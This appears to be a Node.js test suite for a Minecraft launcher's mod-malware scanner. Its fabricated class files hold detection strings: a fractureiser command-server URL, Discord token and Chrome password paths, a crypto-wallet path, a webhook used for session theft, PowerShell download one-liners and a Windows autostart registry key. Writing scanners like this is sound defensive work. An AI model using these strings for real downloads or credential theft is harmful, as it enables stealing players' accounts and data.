'use strict';

/* „Skaner modów”: the look inside a jar (jarlook.js), what is said about each file, what goes over the internet and what never does (modscan.js), and
   the launcher's part of it (services.modScan). The „viruses” here are only words in made-up class files. */

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');
const AdmZip = require('adm-zip');
const { tmpDir, fabricJar, mockFetch, mrVersion } = require('./helpers');
const { lookIntoJar, lookClass, LEVEL } = require('../src/main/jarlook');
const { createModScan, plain } = require('../src/main/modscan');
const { createContent } = require('../src/main/content');
const { createModrinth } = require('../src/main/modrinth');

/** A class file as far as the look inside goes: its head, and its words the way the constant pool holds them. */
const classOf = (words, code = Buffer.alloc(0)) => Buffer.concat([Buffer.from([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 61]), ...words.map((w) => Buffer.concat([Buffer.from([1, w.length >> 8, w.length & 255]), Buffer.from(w)])), code]);
const jarOf = (files) => {
  const zip = new AdmZip();
  for (const [name, data] of Object.entries(files)) zip.addFile(name, Buffer.from(data));
  return zip.toBuffer();
};
const spelled = (word, store) => Buffer.from([...word].flatMap((c, i) => [0x59, 3 + i, 0x10, c.charCodeAt(0), store]));
const looked = async (files) => (await lookIntoJar(jarOf(files))).signs.map((s) => `${s.level}:${s.id}`);
const sha512 = (b) => crypto.createHash('sha512').update(b).digest('hex');

test('the signs no real mod shows', async () => {
  const one = (words, code) => looked({ 'a/B.class': classOf(words, code) });
  assert.deepEqual(await one(['http://85.217.144.130:8080/dl']), ['danger:fractureiser']);
  assert.deepEqual(await one(['dev/neko/nekoclient/Client']), ['danger:fractureiser']);
  assert.deepEqual(await one(['java/net/URL', '(Ljava/lang/String;Ljava/lang/String;ILjava/lang/String;)V', '(Ljava/lang/String;ZLjava/lang/ClassLoader;)Ljava/lang/Class;', 'java/lang/reflect/Constructor', 'java/lang/reflect/Method', '([B)V']), ['danger:fractureiser'], 'its first part, without a word of its own');
  assert.deepEqual(await one(['x'], spelled('java', 0x54)), ['danger:hidden']);
  assert.deepEqual(await one(['java/net/URLClassLoader', 'java/lang/reflect/Method'], spelled('http', 0x55)), ['danger:hidden']);
  assert.deepEqual(await one(['\\discord\\Local Storage\\leveldb\\']), ['danger:tokens']);
  assert.deepEqual(await one(['https://discord.com/api/webhooks/1/x', 'method_1674']), ['danger:session']);
  assert.deepEqual(await one(['https://discordapp.com/api/v9/webhooks/1/x', 'func_148254_d']), ['danger:session'], '1.8.9 too');
  assert.deepEqual(await one(['\\Google\\Chrome\\User Data\\', 'Login Data']), ['danger:passwords']);
  assert.deepEqual(await one(['\\Exodus\\exodus.wallet\\']), ['danger:passwords']);
  assert.deepEqual(await one(['powershell -c (New-Object Net.WebClient).DownloadFile(…)']), ['danger:powershell']);
  assert.deepEqual(await one(['HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run']), ['danger:autostart']);
});

test('what an honest mod may do is no alarm', async () => {
  const one = (words, code) => looked({ 'a/B.class': classOf(words, code) });
  assert.deepEqual(await one(['https://discord.com/api/webhooks/%s/%s']), ['note:webhook'], 'a chat bridge');
  assert.deepEqual(await one(['getAccessToken', 'https://api.minecraftservices.com']), [], 'signing in at Mojang');
  assert.deepEqual(await one(['powershell', '-EncodedCommand', 'Invoke-Expression']), [], 'FancyMenu asks Windows what song is playing');
  assert.deepEqual(await one(['com/x/Licence'], spelled('http', 0x54)), [], 'Axiom spells the address of its licence');
  assert.deepEqual(await one(['(Ljava/lang/String;Ljava/lang/String;ILjava/lang/String;)V', 'java/net/URL']), []);
  assert.deepEqual(await one(['Local Storage', 'User Data', 'Cookies are tasty']), []);
  assert.deepEqual(await looked({ 'tools/ffmpeg.exe': 'MZ', 'a.class': classOf(['java/lang/ProcessBuilder']) }), ['note:program']);
  assert.deepEqual(await looked({ 'media_bridge.ps1': 'Write-Output $title' }), ['note:program']);
  assert.deepEqual(await looked({ 'natives/windows/x64/opus.dll': 'MZ', 'assets/x/lang/en_us.json': '{"a":"powershell DownloadFile"}' }), [], 'a library, and words in a text');
  assert.deepEqual(lookClass(Buffer.from('plain')), []);
});

test('nothing hides in a jar inside a jar, in a script, or behind an odd name; a broken file is not judged', async () => {
  const bad = classOf(['Local Storage\\leveldb']);
  const { signs } = await lookIntoJar(jarOf({ 'META-INF/jars/lib.jar': jarOf({ 'META-INF/jars/deep.jar': jarOf({ 'x/Y.class': bad }) }) }));
  assert.deepEqual(signs, [{ id: 'tokens', level: 'danger', where: 'META-INF/jars/lib.jar → META-INF/jars/deep.jar → x/Y.class' }]);
  const odd = jarOf({ 'x/Y.classZ': bad });
  for (let at = odd.indexOf('classZ'); at >= 0; at = odd.indexOf('classZ')) odd.write('class/', at); // „Y.class/”: programs that look for names take it for a folder, Java does not
  assert.deepEqual((await lookIntoJar(odd)).signs.map((x) => x.id), ['tokens']);
  assert.deepEqual(await looked({ 'run.bat': 'powershell Invoke-WebRequest https://x/y.exe' }), ['danger:powershell', 'note:program']);
  assert.equal((await lookIntoJar(Buffer.from('to nie jest archiwum'))).readable, false);
  assert.deepEqual((await lookIntoJar(jarOf({ 'a.class': Buffer.alloc(30 * 1024 * 1024) }))).signs, [], 'a class of thirty megabytes of nothing is left out');
  for (const [id, level] of Object.entries(LEVEL)) assert.ok(['danger', 'note'].includes(level), id);
  // …and the window has its turn while a big jar is gone through
  let turns = 0;
  await lookIntoJar(jarOf(Object.fromEntries(Array.from({ length: 40 }, (_, i) => [`c${i}.class`, classOf(['x'.repeat(50_000)])]))), { turn: async () => (turns += 1), sliceMs: 0 });
  assert.ok(turns >= 39);
});

test('the window has a sentence for every sign', () => {
  const view = fs.readFileSync(path.join(__dirname, '..', 'src', 'renderer', 'views', 'modscan.js'), 'utf8');
  for (const id of Object.keys(LEVEL)) assert.match(view, new RegExp(`\\n    ${id}: '`), id);
});

/* ── a folder of mods ── */
function world({ modrinth: answers = true, hammer = false } = {}) {
  const dir = tmpDir('skaner');
  const instance = { id: 'i1', name: 'Hammer', dir, mcVersion: '1.21.4', loader: 'fabric' };
  const mods = path.join(dir, 'mods');
  fs.mkdirSync(mods, { recursive: true });
  const put = (name, bytes, age = 60_000) => {
    fs.writeFileSync(path.join(mods, name), bytes);
    const at = new Date(Date.now() - age);
    fs.utimesSync(path.join(mods, name), at, at);
    return bytes;
  };
  const files = {
    sodium: put('sodium-0.6.jar', fabricJar({ id: 'sodium', name: 'Sodium', version: '0.6.5' })),
    fake: put('lithium-mod.jar', fabricJar({ id: 'lithium', name: 'Lithium', version: '0.14' })),
    mine: put('moj-mod.jar', fabricJar({ id: 'mojmod', name: 'Mój mod', version: '1.0' })),
  };
  const known = new Map([[sha512(files.sodium), 'AANobbMI']]);
  const projects = [{ id: 'AANobbMI', slug: 'sodium', title: 'Sodium', icon_url: 'https://cdn.modrinth.com/s.png' }, { id: 'gvQqBUqZ', slug: 'lithium', title: 'Lithium', icon_url: null }];
  const state = { online: answers };
  const fetchFn = mockFetch([
    { match: () => !state.online, status: 503 },
    { match: /\/version_files$/, json: (_u, init) => Object.fromEntries(JSON.parse(init.body).hashes.filter((h) => known.has(h)).map((h) => [h, { id: 'v1', project_id: known.get(h), version_number: '0.6.5', name: 'Sodium 0.6.5' }])) },
    { match: /\/projects\?/, json: (u) => { const ids = JSON.parse(new URL(u).searchParams.get('ids')); return projects.filter((p) => ids.includes(p.id) || ids.includes(p.slug)); } },
  ]);
  const modrinth = createModrinth({ fetchFn, sleep: async () => {} });
  const content = createContent({ modrinth, fetchFn });
  const said = [];
  const looks = [];
  const clock = { t: Date.now() };
  const make = () => createModScan({ content, modrinth, mayHaveHammer: () => hammer, file: path.join(dir, 'modscan.json'), instances: () => [instance], say: (x) => said.push(x), now: () => clock.t, look: (bytes, ...a) => (looks.push(bytes.length), lookIntoJar(bytes, ...a)) });
  return { dir, instance, mods, put, files, state, fetchFn, content, said, looks, clock, make, scan: make() };
}
const verdicts = (res) => Object.fromEntries(res.items.map((i) => [i.file, i.verdict]));

test('known, changed, unknown, dangerous, ours – and only fingerprints ever leave', async () => {
  const w = world({ hammer: true });
  w.put('hammer-client.jar', fabricJar({ id: 'hammerclient', name: 'Hammer Client', version: '3.0.4' }));
  w.put('Hammer-Client-super.jar', fabricJar({ id: 'hammerclient', name: 'Hammer Client', version: '9' }));
  const zip = new AdmZip(fabricJar({ id: 'fpsboost', name: 'FPS Boost', version: '1' }));
  zip.addFile('a/B.class', classOf(['Local Storage\\leveldb']));
  w.put('fps-boost.jar', zip.toBuffer());
  const steps = [];
  const res = await w.scan.scan(w.instance, { onProgress: (p) => steps.push(p) });
  assert.deepEqual(verdicts(res), { 'fps-boost.jar': 'danger', 'Hammer-Client-super.jar': 'changed', 'lithium-mod.jar': 'changed', 'moj-mod.jar': 'unknown', 'sodium-0.6.jar': 'known', 'hammer-client.jar': 'ours' });
  assert.equal(res.items[0].file, 'fps-boost.jar', 'the worst first');
  assert.deepEqual(res.counts, { danger: 1, changed: 2, unknown: 1, unchecked: 0, known: 1, ours: 1 });
  assert.deepEqual([res.offline, res.items.find((i) => i.file === 'lithium-mod.jar').like.slug], [false, 'lithium']);
  assert.equal(steps.at(-1).done, steps.at(-1).total);
  const asked = w.fetchFn.calls.filter((c) => /version_files$/.test(c.url));
  assert.equal(asked.length, 1, 'one question for all of them');
  const body = JSON.parse(asked[0].init.body);
  assert.equal(body.algorithm, 'sha512');
  assert.ok(body.hashes.length === 5 && body.hashes.every((h) => /^[0-9a-f]{128}$/.test(h)));
  const sent = w.fetchFn.calls.map((c) => `${decodeURIComponent(c.url)} ${c.init.body ?? ''}`).join('\n');
  for (const name of ['moj-mod.jar', 'fps-boost.jar', 'FPS Boost', w.dir]) assert.ok(!sent.includes(name), name);
  assert.deepEqual(w.scan.last(w.instance), res);
  assert.equal(plain('Sodium [1.21.4] (Fabric)'), 'sodium');
});

test('the second time nothing is read or asked again; offline it is said, and what is known stays known', async () => {
  const w = world();
  await w.scan.scan(w.instance);
  await new Promise((r) => setTimeout(r, 450));
  const [calls, looks] = [w.fetchFn.calls.filter((c) => /version_files/.test(c.url)).length, w.looks.length];
  const again = w.make(); // another start of the launcher
  assert.equal((await again.scan(w.instance)).counts.known, 1);
  assert.deepEqual([w.fetchFn.calls.filter((c) => /version_files/.test(c.url)).length, w.looks.length], [calls, looks]);
  // half a day later the unknown ones are asked about once more, the known one is not
  w.clock.t += 13 * 3600e3;
  await again.scan(w.instance);
  assert.equal(JSON.parse(w.fetchFn.calls.filter((c) => /version_files/.test(c.url)).at(-1).init.body).hashes.length, 2);
  w.state.online = false;
  w.put('nowy.jar', fabricJar({ id: 'nowy', name: 'Nowy', version: '1' }));
  const offline = await again.scan(w.instance);
  assert.deepEqual([offline.offline, offline.counts.unchecked, offline.counts.known], [true, 1, 1]);
});

test('before a start: only danger, only from the disk, the launcher’s own downloads are not taken apart, and „Graj mimo to” counts', async () => {
  const w = world();
  w.content.setIndexEntry(w.instance, 'mod', 'sodium-0.6.jar', { size: w.files.sodium.length, sha1: crypto.createHash('sha1').update(w.files.sodium).digest('hex'), projectId: 'AANobbMI', versionId: 'v1', title: 'Sodium', versionNumber: '0.6.5' });
  assert.deepEqual(await w.scan.before(w.instance), []);
  assert.equal(w.looks.length, 2, 'the two put in by hand');
  assert.equal(w.fetchFn.calls.length, 0, 'no start waits for the internet');
  // the same file, touched: now it is somebody else's
  w.put('sodium-0.6.jar', new AdmZip(w.files.sodium).toBuffer().fill(0, 0, 0));
  const zip = new AdmZip(w.files.sodium);
  zip.addFile('x/Y.class', classOf(['dev/neko/nekoclient/Client']));
  w.put('sodium-0.6.jar', zip.toBuffer());
  const risk = await w.scan.before(w.instance);
  assert.deepEqual(risk.map((r) => [r.file, r.signs.map((s) => s.id)]), [['sodium-0.6.jar', ['fractureiser']]]);
  w.content.setEnabled(w.instance, 'mod', 'sodium-0.6.jar', false);
  assert.deepEqual(await w.scan.before(w.instance), [], 'switched off: the game does not load it');
  w.content.setEnabled(w.instance, 'mod', 'sodium-0.6.jar', true);
  await w.scan.allow(w.instance, 'sodium-0.6.jar');
  assert.deepEqual(await w.scan.before(w.instance), []);
  const res = await w.scan.scan(w.instance);
  assert.deepEqual([res.items[0].verdict, res.items[0].allowed], ['danger', true], 'the list still says it');
  await assert.rejects(w.scan.allow(w.instance, 'nie-ma.jar'), /nie ma już/);
  assert.deepEqual(await w.scan.before({ ...w.instance, loader: 'vanilla' }), []);
});

test('by itself: what lay there at first is no news, a new jar is – once; a file still being copied is waited for', async () => {
  const w = world();
  w.clock.t += 10_000;
  await w.scan.look();
  assert.deepEqual(w.said, [], 'the player knows his own folder');
  const before = w.fetchFn.calls.length;
  w.clock.t = Date.now();
  w.put('od-kolegi.jar', fabricJar({ id: 'kolega', name: 'Mod kolegi', version: '1' }), 0);
  fs.utimesSync(w.mods, new Date(), new Date(Date.now() + 5000));
  await w.scan.look();
  assert.deepEqual(w.said, [], 'it is only just there');
  assert.equal(w.fetchFn.calls.length, before);
  w.clock.t += 10_000;
  await w.scan.look();
  assert.deepEqual(w.said.map((s) => [s.instance.id, s.items.map((i) => [i.file, i.verdict])]), [['i1', [['od-kolegi.jar', 'unknown']]]]);
  await w.scan.look();
  fs.utimesSync(w.mods, new Date(), new Date(Date.now() + 9000));
  await w.scan.look();
  assert.equal(w.said.length, 1, 'said once');
  // a known one, and one the launcher brought: not a word
  w.put('sodium-kopia.jar', w.files.sodium);
  fs.utimesSync(w.mods, new Date(), new Date(Date.now() + 12_000));
  await w.scan.look();
  assert.equal(w.said.length, 1);
  // a dangerous one is said even when the scanner sees the folder for the first time
  const v = world();
  v.put('zly.jar', jarOf({ 'a.class': classOf(['Local Storage\\leveldb']) }));
  v.clock.t += 10_000;
  await v.scan.look();
  assert.deepEqual(v.said.map((s) => s.items.map((i) => i.file)), [['zly.jar']]);
});

test('the launcher: „Wyłącz plik”, „Zamień na wersję z Modrinth” – the real file goes in, the other is only switched off', async () => {
  const { createServices } = require('../src/main/services');
  const { loadConfig } = require('../src/main/config');
  const root = tmpDir('skaner-uslugi');
  const real = fabricJar({ id: 'lithium', name: 'Lithium', version: '0.15' });
  const version = mrVersion({ id: 'v9', projectId: 'gvQqBUqZ', number: '0.15', mc: ['1.21.4'], file: { name: 'lithium-fabric-0.15.jar', body: real } });
  const project = { id: 'gvQqBUqZ', slug: 'lithium', title: 'Lithium', icon_url: null };
  const fetchFn = mockFetch([
    { match: /\/version_files$/, json: {} },
    { match: /\/projects\?/, json: [project] },
    { match: /\/project\/gvQqBUqZ\/version/, json: [version] },
    { match: /\/project\/gvQqBUqZ/, json: project },
    { match: /cdn\.modrinth\.com/, body: real },
  ]);
  const services = createServices({ root, config: loadConfig(path.join(__dirname, '..', 'launcher.config.json')), accounts: { list: () => [] }, fetchFn });
  const { id } = services.instances.create({ name: 'Test', mcVersion: '1.21.4', loader: 'fabric', optimized: false, hammerClient: false });
  const mods = path.join(services.instances.dir(id), 'mods');
  fs.mkdirSync(mods, { recursive: true });
  fs.writeFileSync(path.join(mods, 'lithium-inny.jar'), fabricJar({ id: 'lithium', name: 'Lithium', version: '0.14', x: 1 }));
  await assert.rejects(services.modScan.replace(id, 'lithium-inny.jar'), /przeskanuj mody/);
  assert.equal((await services.modScan.scan(id)).items[0].verdict, 'changed');
  assert.equal((await services.modScan.replace(id, 'lithium-inny.jar')).title, 'Lithium');
  assert.deepEqual(fs.readdirSync(mods).sort(), ['lithium-fabric-0.15.jar', 'lithium-inny.jar.disabled']);
  services.modScan.off(id, 'lithium-fabric-0.15.jar');
  assert.deepEqual(fs.readdirSync(mods).sort(), ['lithium-fabric-0.15.jar.disabled', 'lithium-inny.jar.disabled'], 'nothing is ever deleted');
});
